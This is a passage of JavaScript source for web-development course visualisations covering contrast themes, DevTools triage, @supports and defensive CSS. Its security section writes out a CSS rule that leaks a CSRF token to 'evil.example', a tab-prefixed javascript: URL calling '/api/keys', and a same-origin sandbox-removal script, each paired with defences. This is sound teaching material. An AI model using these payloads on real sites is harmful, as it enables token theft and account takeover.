                        note: "<b>Conclusion.</b> Never show the shape, state or focus of a control with <code>background-color</code> and <code>box-shadow</code> alone.",
                    },
                ]);
            }
            return trace([
                {
                    stage: sw("normal theme, checked", "#0d9488, visible", "n-done", 410, "n-act"),
                    note: "Keep the normal design and add edges and colors that survive a contrast theme.",
                },
                {
                    stage: codeHTML([".switch-track, .switch-thumb {", "  border: 1px solid transparent;", "}"], { 1: "is-done" }),
                    note: "Step 1: give track and thumb a transparent border. It changes nothing in the normal theme.",
                },
                {
                    stage: sw("contrast theme, unchecked", "system-color border", "n-idle", 260, "n-done"),
                    note: "In a contrast theme those borders are painted, and the thumb is filled with <code>CanvasText</code>. Both shapes are visible.",
                },
                {
                    stage: codeHTML(["@media (forced-colors: active) {", "  input:checked + .switch-track { background: Highlight; }", "  input:checked + .switch-track .switch-thumb { background: HighlightText; }", "}"], { 1: "is-act", 2: "is-act" }),
                    note: "Step 2: express the checked state with the system pair <code>Highlight</code> and <code>HighlightText</code>.",
                },
                {
                    stage: sw("contrast theme, checked", "Highlight", "n-done", 410, "n-idle"),
                    note: "Checked: the thumb moves right and the track fills with the user's <code>Highlight</code> color.",
                },
                {
                    stage: codeHTML(["input:focus-visible + .switch-track {", "  outline: 2px solid transparent;", "  box-shadow: 0 0 0 3px rgb(45 212 191 / 0.35);", "}"], { 1: "is-done", 2: "is-act" }),
                    note: "Step 3: a transparent outline next to the <code>box-shadow</code>, never <code>outline: none</code>.",
                },
                {
                    stage: sw("contrast theme, focused", "system focus ring", "n-done", 410, "n-idle", "n-act"),
                    note: "On Tab the shadow is stripped but the outline is painted in a system color, so focus stays visible.",
                },
                {
                    stage: factRow("check", [{ t: "shape", c: "is-done" }, { t: "state", c: "is-done" }, { t: "focus", c: "is-done" }, { t: "light, dark, contrast", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Transparent borders and outlines plus system color keywords keep a custom switch usable in every theme.",
                },
            ]);
        },
    };

    VIZ["t41-css-security-privacy"] = {
        title: "HTML & CSS Security Boundaries: CSP, Sandbox Iframes & :visited Privacy",
        legend: [["lg-act", "current step"], ["lg-out", "attack works"], ["lg-done", "browser defence"]],
        build() {
            const step = (note, ...parts) => ({ stage: stackHTML(...parts), note });
            const leak = [
                "<input name=\"csrf\" value=\"a9f3\">",
                "input[value^=\"a\"] ~ p { background: url(//evil.example/?c=a) }",
                "input[value^=\"b\"] ~ p { background: url(//evil.example/?c=b) }",
            ];
            return trace([
                step("A profile page blocks every script with <code>script-src 'none'</code>, but lets users add their own <code>&lt;style&gt;</code>. The same page holds a secret token <code>a9f3</code> in an attribute.",
                    codeHTML(leak, { 0: "is-act" }),
                    factRow("JavaScript", [{ t: "blocked by CSP", c: "is-done" }])),
                step("The attacker writes one rule per possible first letter. A hidden input paints nothing, so each rule styles the element after it. Only <code>value^=\"a\"</code> matches.",
                    codeHTML(leak, { 1: "is-act", 2: "is-cmp" }),
                    factRow("match", [{ t: "a: yes", c: "is-bad" }, { t: "b: no", c: "is-cmp" }])),
                step("The matching rule loads an image from the attacker's server. That request tells them the first letter is <code>a</code>. More rules find the next letters, with zero JavaScript.",
                    codeHTML(leak, { 1: "is-out" }),
                    factRow("evil.example log", [{ t: "GET /?c=a", c: "is-bad" }, { t: "secret starts with a", c: "is-bad" }])),
                step("Defence: <code>style-src 'self'</code> with no <code>'unsafe-inline'</code> rejects the injected <code>&lt;style&gt;</code>, and <code>img-src 'self'</code> blocks the request to another host.",
                    codeHTML(["Content-Security-Policy:", "  style-src 'self' 'nonce-r4nd0m';", "  img-src 'self'"], { 1: "is-done", 2: "is-done" }),
                    factRow("attack", [{ t: "rule refused", c: "is-done" }, { t: "request blocked", c: "is-done" }])),
                step("A second attack is clickjacking. Your Delete Account page sits in an <code>opacity: 0</code> iframe on top of a fake prize button. The click goes to the invisible page.",
                    panesHTML([
                        { title: "What the user sees", items: [{ text: "Claim Free Prize", cls: "is-act" }] },
                        { title: "What gets the click", items: [{ text: "Delete Account (opacity: 0)", cls: "is-out" }] },
                    ])),
                step("The header <code>frame-ancestors 'none'</code> stops the framing. It must be an HTTP header: the browser ignores it inside a <code>&lt;meta&gt;</code> tag.",
                    factRow("HTTP header", [{ t: "frame-ancestors 'none'", c: "is-done" }]),
                    factRow("meta tag", [{ t: "frame-ancestors ignored", c: "is-bad" }]),
                    factRow("iframe", [{ t: "refused to load", c: "is-done" }])),
                step("A third risk is history sniffing: a site adds many links and tries to read which ones are <code>:visited</code>. So <code>:visited</code> may change only colors, not images, opacity or size.",
                    codeHTML(["a:visited { color: #c084fc }", "a:visited { background-image: url(x.png) }", "a:visited { opacity: 0.5; width: 200px }"], { 0: "is-done", 1: "is-out", 2: "is-out" })),
                step("JavaScript cannot read the color either: <code>getComputedStyle(a).color</code> returns the unvisited <code>:link</code> color, while the user sees the visited one.",
                    panesHTML([
                        { title: "Screen (user)", items: [{ text: "link is purple (visited)", cls: "is-done" }] },
                        { title: "getComputedStyle (script)", items: [{ text: "link is blue (:link)", cls: "is-cmp" }] },
                    ])),
                step("<b>Conclusion.</b> CSS and HTML can leak and trick without scripts. Send a strict CSP and <code>frame-ancestors</code> as HTTP headers, keep user CSS away from secret pages, and check URLs with an allowlist.",
                    factRow("CSS leak", [{ t: "style-src + img-src", c: "is-done" }]),
                    factRow("clickjacking", [{ t: "frame-ancestors 'none'", c: "is-done" }]),
                    factRow("history", [{ t: ":visited limits", c: "is-done" }])),
            ]);
        },
    };

    VIZ["q41-security-defences"] = {
        title: "Defeating Two Account-Takeover Flaws: Obfuscated javascript: URL & Sandbox Escape",
        legend: [["lg-act", "current step"], ["lg-out", "exploit works"], ["lg-done", "safe"]],
        options: [
            { value: "hardened", label: "Optimal: new URL() Allowlist + Opaque sandbox='' Iframe" },
            { value: "vulnerable", label: "Baseline Bug: startsWith('javascript:') + Same-Origin Sandbox" },
        ],
        build(opt = "hardened") {
            const step = (note, ...parts) => ({ stage: stackHTML(...parts), note });
            if (opt === "vulnerable") {
                const check = ["if (!url.startsWith(\"javascript:\"))", "  link.href = url;"];
                const frame = "<iframe src=\"/preview/readme\" sandbox=\"allow-scripts allow-same-origin\">";
                return trace([
                    step("The page shows a user's website link after one text check, and shows the user's README in an iframe on the same origin.",
                        codeHTML(check),
                        codeHTML([frame])),
                    step("The attacker saves a URL with a tab in front and mixed case: <code>\\tJavaScript:fetch('/api/keys')</code>.",
                        factRow("url", [{ t: "\\tJavaScript:fetch('/api/keys')", c: "is-act" }]),
                        codeHTML(check, { 0: "is-act" })),
                    step("The string starts with a tab, not with <code>j</code>. So <code>startsWith</code> returns <code>false</code>, the check passes and the link is rendered.",
                        factRow("startsWith", [{ t: "false", c: "is-bad" }]),
                        codeHTML(check, { 1: "is-out" })),
                    step("The browser's URL parser removes the leading tab and ignores case. A visitor clicks the link and the script runs with their session.",
                        factRow("browser reads", [{ t: "javascript:fetch('/api/keys')", c: "is-bad" }]),
                        factRow("on click", [{ t: "runs as the visitor", c: "is-bad" }])),
                    step("Second flaw: the README frame has <code>allow-scripts</code> and <code>allow-same-origin</code>, and it comes from your own origin.",
                        codeHTML([frame], { 0: "is-act" }),
                        factRow("frame", [{ t: "scripts run", c: "is-act" }, { t: "same origin as app", c: "is-act" }])),
                    step("Because the origins match, a script in the frame can reach its own <code>&lt;iframe&gt;</code> element and remove the <code>sandbox</code> attribute.",
                        codeHTML(["window.frameElement.removeAttribute(\"sandbox\");", "location.reload();"], { 0: "is-out" })),
                    step("The reload runs with no sandbox at all. The README script now has the full rights of your app.",
                        factRow("sandbox", [{ t: "gone", c: "is-bad" }]),
                        factRow("script can use", [{ t: "cookies sent", c: "is-bad" }, { t: "app DOM", c: "is-bad" }, { t: "API calls", c: "is-bad" }])),
                    step("<b>Conclusion.</b> A text blacklist misses what the parser accepts, and scripts plus same origin cancels the sandbox. Both flaws give away the account.",
                        factRow("flaw 1", [{ t: "blacklist bypassed", c: "is-bad" }]),
                        factRow("flaw 2", [{ t: "sandbox removed", c: "is-bad" }])),
                ]);
            }
            const fn = ["const u = new URL(input);", "return u.protocol === \"https:\" || u.protocol === \"http:\"", "  ? u.href : \"#\";"];
            return trace([
                step("Goal: show a user's link and README without running their code. The hostile input is <code>\\tJavaScript:alert(1)</code>.",
                    factRow("input", [{ t: "\\tJavaScript:alert(1)", c: "is-act" }]),
                    codeHTML(fn)),
                step("<code>new URL()</code> reads the text the same way the browser does when it navigates: the tab is removed and the protocol becomes lower case.",
                    codeHTML(fn, { 0: "is-act" }),
                    factRow("u.protocol", [{ t: "javascript:", c: "is-act" }])),
                step("The allowlist accepts only <code>https:</code> and <code>http:</code>. <code>javascript:</code> is not on it, so the link becomes <code>#</code>.",
                    codeHTML(fn, { 1: "is-act", 2: "is-done" }),
                    factRow("href", [{ t: "#", c: "is-done" }])),
                step("A normal address passes unchanged. An address that cannot be parsed throws, and the <code>catch</code> also returns <code>#</code>.",
                    factRow("https://ada.example/cv", [{ t: "kept", c: "is-done" }]),
                    factRow("not a url", [{ t: "throws, so #", c: "is-done" }])),
                step("The README goes into <code>srcdoc</code> with an empty <code>sandbox</code> attribute. No flag is given back.",
                    codeHTML(["<iframe title=\"README preview\"", "  srcdoc=\"...\"", "  sandbox=\"\"", "  referrerpolicy=\"no-referrer\"></iframe>"], { 2: "is-done" })),
                step("With no flags, scripts and forms are off, popups are off, and the frame gets its own opaque origin.",
                    factRow("scripts", [{ t: "blocked", c: "is-done" }]),
                    factRow("forms, popups", [{ t: "blocked", c: "is-done" }]),
                    factRow("origin", [{ t: "opaque: null", c: "is-done" }])),
                step("So the escape fails twice: no script can run, and even a script could not touch a parent of another origin.",
                    factRow("removeAttribute('sandbox')", [{ t: "never runs", c: "is-done" }]),
                    factRow("parent cookies and DOM", [{ t: "unreachable", c: "is-done" }])),
                step("<b>Conclusion.</b> Allow only known protocols through <code>new URL()</code>, and frame untrusted HTML with <code>sandbox=\"\"</code>. Add <code>frame-ancestors</code> and CSP headers as a second layer.",
                    factRow("link", [{ t: "protocol allowlist", c: "is-done" }]),
                    factRow("preview", [{ t: "sandbox with no flags", c: "is-done" }])),
            ]);
        },
    };

    VIZ["t42-devtools-diagnostics"] = {
        title: "60-Second DevTools Triage Workflow: Cascade, Overlays, :hov & Paint Flashing",
        legend: [["lg-act", "inspecting"], ["lg-out", "the problem"], ["lg-done", "cause found"]],
        build() {
            const step = (note, ...parts) => ({ stage: stackHTML(...parts), note });
            return trace([
                step("A card looks wrong. Guessing with random <code>width: 100%</code> or <code>z-index: 999</code> wastes time. First name the symptom, then open the matching DevTools view.",
                    factRow("symptoms", [{ t: "rule ignored", c: "is-act" }, { t: "columns off", c: "is-act" }, { t: "page scrolls sideways", c: "is-act" }, { t: "stutter", c: "is-act" }])),
                step("Your <code>color</code> is crossed out. Open <code>Elements</code>, then <code>Computed</code>, and expand <code>color</code>: every competing rule is listed, winner first, with file, layer and specificity.",
                    panesHTML([{ title: "Computed: color", items: [{ text: ".card h2 (unlayered) wins", cls: "is-done" }, { text: "@layer components .title", cls: "is-out" }] }])),
                step("A property can also be dimmed with an info badge. Hover it: <code>width</code> has no effect on an element with <code>display: inline</code>.",
                    codeHTML(["span.badge {", "  width: 240px;   /* inactive: inline */", "}"], { 1: "is-out" }),
                    factRow("fix", [{ t: "display: inline-block", c: "is-done" }])),
                step("Columns do not line up? Click the <code>grid</code> or <code>subgrid</code> badge on the element. The overlay draws line numbers, track sizes and gaps on the page.",
                    factRow("badges", [{ t: "grid", c: "is-act" }, { t: "subgrid", c: "is-act" }, { t: "flex", c: "is-cmp" }]),
                    factRow("overlay shows", [{ t: "lines 1 to -1", c: "is-done" }, { t: "1fr in px", c: "is-done" }, { t: "gap", c: "is-done" }])),
                step("Page scrolls sideways? Ask the Console which element ends past the screen edge. At <code>390px</code> the hero orb ends at <code>442</code>.",
                    codeHTML(["[...document.querySelectorAll(\"*\")].filter(el =>", "  el.getBoundingClientRect().right > document.documentElement.clientWidth)"]),
                    factRow("result", [{ t: "div.hero-glow-orb +52px", c: "is-bad" }])),
                step("A tooltip disappears when you move to DevTools. Use <code>:hov</code> in Styles to force <code>:hover</code> or <code>:focus-within</code>. If a script closes it, press <code>F8</code> to pause.",
                    factRow(":hov", [{ t: ":hover forced", c: "is-act" }, { t: ":focus-within", c: "is-cmp" }]),
                    factRow("tooltip", [{ t: "stays open", c: "is-done" }])),
                step("Without changing your computer settings, the <code>Rendering</code> panel can emulate dark mode, reduced motion, forced colors and print.",
                    factRow("emulate", [{ t: "prefers-color-scheme", c: "is-act" }, { t: "reduced motion", c: "is-act" }, { t: "forced-colors", c: "is-act" }, { t: "print", c: "is-act" }])),
                step("Stutter? Turn on <code>Paint flashing</code>. Animating <code>left</code> flashes green on every frame. Animating <code>transform</code> shows no new flashes.",
                    panesHTML([
                        { title: "animate left", items: [{ text: "repaint every frame", cls: "is-out" }] },
                        { title: "animate transform", items: [{ text: "no repaint", cls: "is-done" }] },
                    ])),
                step("<b>Conclusion.</b> Match the symptom to the tool: Computed for lost rules, overlays for tracks, a rect scan for overflow, <code>:hov</code> for states, Rendering for emulation and paint.",
                    factRow("lost rule", [{ t: "Computed", c: "is-done" }]),
                    factRow("tracks", [{ t: "grid overlay", c: "is-done" }]),
                    factRow("overflow", [{ t: "rect scan", c: "is-done" }]),
                    factRow("stutter", [{ t: "Paint flashing", c: "is-done" }])),
            ]);
        },
    };

    VIZ["q42-devtools-triage"] = {
        title: "Finding Ghost Mobile Overflow: Destructive border: 1px Hack vs Rect Scan + outline",
        legend: [["lg-act", "current step"], ["lg-out", "problem"], ["lg-done", "safe"]],
        options: [
            { value: "clean", label: "Optimal: clientWidth Rect Scan + outline + overflow-x: clip" },
            { value: "border-bug", label: "Baseline Anti-Pattern: * { border: 1px solid red }" },
        ],
        build(opt = "clean") {
            const step = (note, ...parts) => ({ stage: stackHTML(...parts), note });
            const page = (items) => factRow("right edge", items);
            if (opt === "border-bug") {
                return trace([
                    step("On a <code>390px</code> phone the page scrolls sideways to <code>442px</code>. Somewhere one element is <code>52px</code> too wide.",
                        factRow("screen", [{ t: "390px", c: "is-cmp" }]),
                        factRow("page", [{ t: "442px (+52px)", c: "is-bad" }])),
                    step("A teammate adds a red border to every element to see the boxes.",
                        codeHTML(["* {", "  border: 1px solid red;", "}"], { 1: "is-act" })),
                    step("A border takes real space: <code>1px</code> on each side of every box. The layout you are measuring is now a different layout.",
                        factRow("one box", [{ t: "left +1px", c: "is-act" }, { t: "right +1px", c: "is-act" }, { t: "= 2px", c: "is-bad" }])),
                    step("In nested boxes it adds up. <code>10</code> levels of wrappers lose <code>20px</code> of room for the content in the middle.",
                        factRow("10 levels", [{ t: "10 x 2px = 20px", c: "is-bad" }])),
                    step("Tight rows no longer fit. Grid columns shift and navigation items wrap: <code>14</code> new bugs appear.",
                        factRow("grid", [{ t: "columns shifted", c: "is-bad" }]),
                        factRow("navbar", [{ t: "items wrapped", c: "is-bad" }]),
                        factRow("new bugs", [{ t: "14", c: "is-bad" }])),
                    step("The real cause, a decorative orb, looks like just one more red box among hundreds. You cannot tell the old overflow from the new ones.",
                        page([{ t: "orb: ?", c: "is-cmp" }, { t: "grid: ?", c: "is-cmp" }, { t: "nav: ?", c: "is-cmp" }])),
                    step("The cure is to debug with <code>outline</code>. It is drawn on top and takes no space, so nothing moves.",
                        codeHTML(["* {", "  outline: 1px solid rgb(244 63 94 / 0.4);", "}"], { 1: "is-done" }),
                        factRow("layout change", [{ t: "0px", c: "is-done" }])),
                    step("<b>Conclusion.</b> Never use <code>border</code> to look for overflow, because it changes the thing you measure. Use <code>outline</code> or a rect scan.",
                        factRow("border", [{ t: "changes layout", c: "is-bad" }]),
                        factRow("outline", [{ t: "changes nothing", c: "is-done" }])),
                ]);
            }
            const scan = ["const w = document.documentElement.clientWidth;", "[...document.querySelectorAll(\"*\")]", "  .filter(el => el.getBoundingClientRect().right > w);"];
            return trace([
                step("On a <code>390px</code> phone the page scrolls sideways to <code>442px</code>. We want the guilty element without changing the layout.",
                    factRow("screen", [{ t: "390px", c: "is-cmp" }]),
                    factRow("page", [{ t: "442px (+52px)", c: "is-bad" }])),
                step("Read the real width of the page area with <code>clientWidth</code>: here <code>w = 390</code>.",
                    codeHTML(scan, { 0: "is-act" }),
                    factRow("w", [{ t: "390", c: "is-act" }])),
                step("Check each element's right edge. <code>main</code> ends at <code>390</code>, which is not greater than <code>390</code>, so it passes.",
                    codeHTML(scan, { 2: "is-act" }),
                    page([{ t: "main: 390 ok", c: "is-done" }, { t: "nav: 390 ok", c: "is-done" }])),
                step("<code>div.hero-glow-orb</code> ends at <code>442</code>. <code>442 - 390 = 52px</code>: exactly the blank strip.",
                    codeHTML(scan, { 2: "is-act" }),
                    page([{ t: "main: 390 ok", c: "is-done" }, { t: "hero-glow-orb: 442", c: "is-bad" }])),
                step("To see its box, add an <code>outline</code>. It takes no layout space, so the numbers you just measured stay true.",
                    codeHTML([".debug-wireframe * {", "  outline: 1px solid rgb(56 189 248 / 0.35);", "}"], { 1: "is-done" }),
                    factRow("layout change", [{ t: "0px", c: "is-done" }])),
                step("The orb is decoration, so clip it at the hero section. The wrapper is the section around the orb.",
                    codeHTML([".hero-section {", "  position: relative;", "  overflow-x: clip;", "}"], { 2: "is-act" }),
                    factRow("orb outside the hero", [{ t: "52px cut off", c: "is-done" }])),
                step("Why <code>clip</code> and not <code>hidden</code>? <code>hidden</code> makes a scroll container, which can stop a <code>position: sticky</code> child from sticking. <code>clip</code> does not.",
                    panesHTML([
                        { title: "overflow-x: hidden", items: [{ text: "new scroll container", cls: "is-out" }] },
                        { title: "overflow-x: clip", items: [{ text: "only cuts, sticky works", cls: "is-done" }] },
                    ])),
                step("Run the scan again. The orb's box still ends at <code>442</code>, but the page width is now <code>390px</code> and nothing scrolls sideways.",
                    factRow("scrollWidth", [{ t: "390", c: "is-done" }]),
                    factRow("clientWidth", [{ t: "390", c: "is-done" }])),
                step("<b>Conclusion.</b> Measure first: scan the right edges, outline without moving anything, and clip only the decoration that sticks out.",
                    factRow("steps", [{ t: "scan", c: "is-done" }, { t: "outline", c: "is-done" }, { t: "overflow-x: clip", c: "is-done" }])),
            ]);
        },
    };

    VIZ["t43-supports-and-auditing"] = {
        title: "Coupled @supports Progressive Enhancement & The 57% Automated A11y Ceiling",
        legend: [["lg-act", "current step"], ["lg-out", "blind spot"], ["lg-done", "checked"]],
        build() {
            const step = (note, ...parts) => ({ stage: stackHTML(...parts), note });
            const base = ".nav { background: rgb(17 21 26 / 0.95) }";
            const css = [base, "@supports (backdrop-filter: blur(12px)) {", "  .nav { background: rgb(17 21 26 / 0.68);", "         backdrop-filter: blur(12px) } }"];
            return trace([
                step("Write the fallback first, outside any query. This bar is almost opaque, so it is readable in every browser.",
                    codeHTML(css, { 0: "is-act" }),
                    factRow("bar", [{ t: "95% solid: readable", c: "is-done" }])),
                step("Then enhance inside a positive <code>@supports</code>. The browser enters the block only if it knows <code>backdrop-filter</code>.",
                    codeHTML(css, { 1: "is-act" }),
                    factRow("test", [{ t: "supported? enter block", c: "is-act" }])),
                step("Inside, the low alpha and the blur arrive together. Without support the block is skipped and the solid bar stays.",
                    codeHTML(css, { 2: "is-done", 3: "is-done" }),
                    panesHTML([
                        { title: "supports blur", items: [{ text: "0.68 + blur: glass", cls: "is-done" }] },
                        { title: "no support", items: [{ text: "0.95 solid bar", cls: "is-done" }] },
                    ])),
                step("Do not put the fallback in <code>@supports not (...)</code>. A browser that does not understand <code>@supports</code> or a <code>selector()</code> test skips that block too.",
                    codeHTML(["@supports not (grid-template-rows: subgrid) {", "  .card { display: flex }  /* may never apply */", "}"], { 0: "is-out", 1: "is-out" })),
                step("Now test the page. An automated axe-core run finds clear DOM errors: missing <code>alt</code> or label, invalid ARIA, low static contrast. That is about 30 to 57% of issues.",
                    panesHTML([{ title: "axe-core can catch", items: [{ text: "missing alt / label", cls: "is-done" }, { text: "invalid ARIA", cls: "is-done" }, { text: "low contrast", cls: "is-done" }] }])),
                step("It cannot judge meaning or behaviour. <code>alt=\"chart.png\"</code> passes, and a clickable <code>&lt;div&gt;</code> that no keyboard can reach passes too.",
                    panesHTML([{ title: "axe-core says nothing", items: [{ text: "alt=\"chart.png\"", cls: "is-out" }, { text: "<div onclick>", cls: "is-out" }, { text: "wrong Tab order, lost focus", cls: "is-out" }] }])),
                step("So add a short manual pass with the keyboard and a screen reader.",
                    factRow("keys", [{ t: "Tab", c: "is-act" }, { t: "Shift+Tab", c: "is-act" }, { t: "Enter", c: "is-act" }, { t: "Space", c: "is-act" }, { t: "Escape", c: "is-act" }])),
                step("Screenshot tests need a calm page, or they fail at random: stop animations, wait for fonts and hide values that change on each run.",
                    codeHTML(["await page.evaluate(() => document.fonts.ready);", "await expect(page).toHaveScreenshot({", "  animations: \"disabled\", mask: [liveMetric] });"], { 0: "is-act", 2: "is-act" })),
                step("<b>Conclusion.</b> Solid fallback first and coupled enhancement inside <code>@supports</code>. Then automated checks, a manual keyboard pass and steady screenshots, because each one finds different bugs.",
                    factRow("CSS", [{ t: "fallback + @supports", c: "is-done" }]),
                    factRow("tests", [{ t: "axe", c: "is-done" }, { t: "keyboard", c: "is-done" }, { t: "screenshots", c: "is-done" }])),
            ]);
        },
    };

    VIZ["q43-supports-progressive"] = {
        title: "Frosted Navbar Degradation: Uncoupled 0.55 Alpha vs Coupled Positive @supports",
        legend: [["lg-act", "rule in play"], ["lg-out", "text collides"], ["lg-done", "readable"]],
        options: [
            { value: "coupled", label: "Optimal: 0.96 Base + Coupled @supports & reduced-transparency" },
            { value: "uncoupled", label: "Baseline Bug: Unconditional 0.55 Alpha Background" },
        ],
        build(opt = "coupled") {
            const step = (note, ...parts) => ({ stage: stackHTML(...parts), note });
            const seen = (bg, blur, result, c) => factRow("navbar", [{ t: bg, c: "is-cmp" }, { t: blur, c: "is-cmp" }, { t: result, c }]);
            if (opt === "uncoupled") {
                const css = [".nav {", "  background: rgb(15 23 42 / 0.55);", "  backdrop-filter: blur(14px);", "}"];
                return trace([
                    step("The sticky bar has white links, a <code>55%</code> opaque background and a blur. Both lines apply with no check.",
                        codeHTML(css, { 1: "is-act", 2: "is-act" })),
                    step("Where blur works, the text behind is smeared and the links stay readable. This is what the author tested.",
                        seen("alpha 0.55", "blur on", "readable", "is-done")),
                    step("Now a browser without <code>backdrop-filter</code>, or a user who turned blur off with Reduce Transparency: that line does nothing.",
                        codeHTML(css, { 2: "is-out" }),
                        seen("alpha 0.55", "no blur", "?", "is-act")),
                    step("The background line still applies. Nothing links it to the blur, so <code>45%</code> of whatever is behind shows through sharply.",
                        codeHTML(css, { 1: "is-act", 2: "is-out" }),
                        factRow("shows through", [{ t: "45% of the page, sharp", c: "is-bad" }])),
                    step("The user scrolls. A white article heading moves under the white nav links.",
                        factRow("on top", [{ t: "white: Documentation", c: "is-act" }]),
                        factRow("behind", [{ t: "white heading", c: "is-bad" }])),
                    step("White on white, both sharp: contrast falls to about <code>1.1:1</code>. Normal text needs <code>4.5:1</code>.",
                        factRow("contrast", [{ t: "1.1:1 fail", c: "is-bad" }, { t: "needed 4.5:1", c: "is-cmp" }])),
                    step("The fix has two parts: keep <code>0.96</code> outside, and move both the low alpha and the blur inside <code>@supports</code>.",
                        codeHTML([".nav { background: rgb(15 23 42 / 0.96) }", "@supports (backdrop-filter: blur(14px)) {", "  .nav { /* 0.68 + blur together */ } }"], { 0: "is-done", 2: "is-done" })),
                    step("<b>Conclusion.</b> A low alpha depends on the blur. Never write it where it can apply alone.",
                        factRow("alpha without blur", [{ t: "unreadable", c: "is-bad" }]),
                        factRow("alpha with blur only", [{ t: "safe", c: "is-done" }])),
                ]);
            }
            const css = [
                ".glass-nav { background: rgb(15 23 42 / 0.96) }",
                "@supports (backdrop-filter: blur(14px)) {",
                "  .glass-nav { background: rgb(15 23 42 / 0.68);",
                "    backdrop-filter: blur(14px) saturate(140%) } }",
                "@media (prefers-reduced-transparency: reduce) {",
                "  .glass-nav { background: rgb(15 23 42 / 0.96);",
                "    backdrop-filter: none } }",
            ];
            return trace([
                step("Start with the base rule only: a <code>96%</code> opaque bar. It needs no special feature.",
                    codeHTML(css, { 0: "is-act" }),
                    seen("alpha 0.96", "no blur", "readable", "is-done")),
                step("Next the browser tests <code>@supports (backdrop-filter: blur(14px))</code>. The answer is yes or no.",
                    codeHTML(css, { 1: "is-act" }),
                    factRow("supported?", [{ t: "yes: enter", c: "is-act" }, { t: "no: skip", c: "is-cmp" }])),
                step("No support: the whole block is skipped. The bar stays solid, so nothing is lost but the glass look.",
                    codeHTML(css, { 0: "is-done", 1: "is-cmp", 2: "is-cmp", 3: "is-cmp" }),
                    seen("alpha 0.96", "no blur", "readable", "is-done")),
                step("Support: alpha drops to <code>0.68</code> and the blur is added in the same rule. The two can never be separated.",
                    codeHTML(css, { 2: "is-done", 3: "is-done" }),
                    seen("alpha 0.68", "blur on", "readable glass", "is-done")),
                step("A user turns on Reduce Transparency. The media query comes after <code>@supports</code> with the same specificity, so it wins.",
                    codeHTML(css, { 4: "is-act", 5: "is-act", 6: "is-act" }),
                    seen("alpha 0.96", "no blur", "readable", "is-done")),
                step("Why <code>reduce</code> and not <code>no-preference</code>? A browser that does not know the feature never matches it. Glass written under <code>no-preference</code> would be lost there.",
                    factRow("unknown feature", [{ t: "never matches", c: "is-act" }]),
                    factRow("with reduce", [{ t: "glass kept", c: "is-done" }]),
                    factRow("with no-preference", [{ t: "glass lost", c: "is-bad" }])),
                step("Three kinds of visitor, three results, all readable.",
                    panesHTML([
                        { title: "blur supported", items: [{ text: "0.68 glass", cls: "is-done" }] },
                        { title: "no blur support", items: [{ text: "0.96 solid", cls: "is-done" }] },
                        { title: "reduce transparency", items: [{ text: "0.96 solid", cls: "is-done" }] },
                    ])),
                step("<b>Conclusion.</b> Readable base first, dependent declarations together inside a positive <code>@supports</code>, then give solid back to users who ask for it.",
                    factRow("order", [{ t: "base 0.96", c: "is-done" }, { t: "@supports glass", c: "is-done" }, { t: "reduce: solid", c: "is-done" }])),
            ]);
        },
    };

    VIZ["t44-defensive-css"] = {
        title: "Defensive CSS Under Adversarial Content: German +40% i18n, Long Tokens & 200% Zoom",
        legend: [["lg-act", "hostile input"], ["lg-out", "mockup CSS breaks"], ["lg-done", "defensive CSS holds"]],
        build() {
            const step = (note, ...parts) => ({ stage: stackHTML(...parts), note });
            const cmp = (input, bad, good) => [
                factRow("input", [{ t: input, c: "is-act" }]),
                factRow("mockup CSS", [{ t: bad, c: "is-bad" }]),
                factRow("defensive CSS", [{ t: good, c: "is-done" }]),
            ];
            return trace([
                step("The design shows short English titles, perfect photos and four menu items. Real data is longer, broken or bigger. We test one card against it.",
                    factRow("mockup", [{ t: "Edit", c: "is-cmp" }, { t: "Ada", c: "is-cmp" }, { t: "16:9 photo", c: "is-cmp" }])),
                step("Text zoomed to <code>200%</code>: a fixed <code>height: 64px</code> cuts it. <code>min-block-size: 64px</code> lets the box grow.",
                    ...cmp("200% text zoom", "height: 64px clips", "min-block-size grows")),
                step("German labels are about <code>40%</code> longer. <code>space-between</code> alone lets two items touch. Add <code>gap</code> and <code>flex-wrap: wrap</code>.",
                    ...cmp("+40% label length", "items collide", "gap: 1rem, wraps")),
                step("A <code>90</code>-character token has no spaces. A flex item does not shrink below it: set <code>min-inline-size: 0</code> and <code>overflow-wrap: break-word</code>.",
                    ...cmp("90-char token", "card is blown wide", "token wraps inside")),
                step("A tall photo or a <code>404</code> avatar. Use <code>object-fit: cover</code> with a fixed ratio and a background color behind it.",
                    ...cmp("tall or missing image", "stretched or empty", "cropped, tinted frame")),
                step("Scrolling to the end of a drawer moves the page behind it. <code>overscroll-behavior: contain</code> stops the scroll there.",
                    ...cmp("scroll past drawer end", "page scrolls too", "scroll stays inside")),
                step("A short tab has no scrollbar, a long one does, so the page jumps sideways. <code>scrollbar-gutter: stable</code> keeps the space reserved.",
                    ...cmp("short tab to long tab", "layout jumps", "no movement")),
                step("A decorative gradient over a card catches clicks. <code>pointer-events: none</code> lets them pass to the button below.",
                    ...cmp("click through overlay", "button is blocked", "button gets the click")),
                step("<b>Conclusion.</b> Treat long text, zoom, missing images and scrolling as normal input from day one. Each needs only a line or two of CSS.",
                    factRow("habits", [{ t: "min-block-size", c: "is-done" }, { t: "gap + wrap", c: "is-done" }, { t: "min-inline-size: 0", c: "is-done" }, { t: "object-fit", c: "is-done" }, { t: "contain", c: "is-done" }])),
            ]);
        },
    };

    VIZ["q44-defensive-stress-test"] = {
        title: "Profile Header Stress Test: 4 Simultaneous Adversarial Inputs",
        legend: [["lg-act", "current input"], ["lg-out", "breaks"], ["lg-done", "holds"]],
        options: [
            { value: "defensive", label: "Optimal: flex-wrap + gap + min-block-size + min-inline-size:0 + cover" },
            { value: "fragile", label: "Baseline: height: 72px + Unwrapped space-between" },
        ],
        build(opt = "defensive") {
            const step = (note, ...parts) => ({ stage: stackHTML(...parts), note });
            const head = (a, b, c) => panesHTML([
                { title: "avatar", items: [a] },
                { title: "name", items: [b] },
                { title: "button", items: [c] },
            ]);
            const it = (text, cls) => ({ text, cls });
            if (opt === "fragile") {
                const css = [".profile-fragile {", "  display: flex;", "  justify-content: space-between;", "  height: 72px;", "}"];
                return trace([
                    step("The header works with mockup data: a square photo, a short name and an <code>Edit</code> button in a <code>72px</code> row.",
                        codeHTML(css),
                        head(it("48 x 48", "is-done"), it("Ada", "is-done"), it("Edit", "is-done"))),
                    step("Input 1: a <code>600 x 1400</code> portrait in a <code>48 x 48</code> box. With no <code>object-fit</code> the face is squashed about <code>2.3</code> times.",
                        head(it("squashed 2.3x", "is-out"), it("Ada", ""), it("Edit", ""))),
